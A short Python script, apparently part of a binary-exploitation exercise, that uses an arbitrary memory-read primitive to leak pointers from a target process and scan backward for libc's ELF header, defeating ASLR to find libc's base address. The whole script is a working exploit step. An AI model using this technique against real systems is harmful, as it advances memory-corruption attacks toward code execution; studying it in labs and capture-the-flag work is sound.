#!/usr/bin/env python3
"""Locate the ASLR base of libc without relying on a local libc version."""
import struct

from arbitrary_read import MemoryReader


def main() -> None:
    reader = MemoryReader()
    try:
        globals_ = reader.read(0x404020, 0x20)
        pointers = struct.unpack("<4Q", globals_)
        print("global pointers:", *(hex(x) for x in pointers))
        start = next(x for x in pointers if x >> 40) & ~0xFFF
        # The ELF header is at the mapping's first page.  A 16 MiB range covers
        # normal glibc image sizes while keeping every read within this process.
        for candidate in range(start, start - 0x1000000, -0x1000):
            if reader.read(candidate, 4) == b"\x7fELF":
                print(f"libc_base={candidate:#x}")
                return
        raise RuntimeError("ELF header was not found below the leaked libc pointer")
    finally:
        reader.close()


if __name__ == "__main__":
    main()
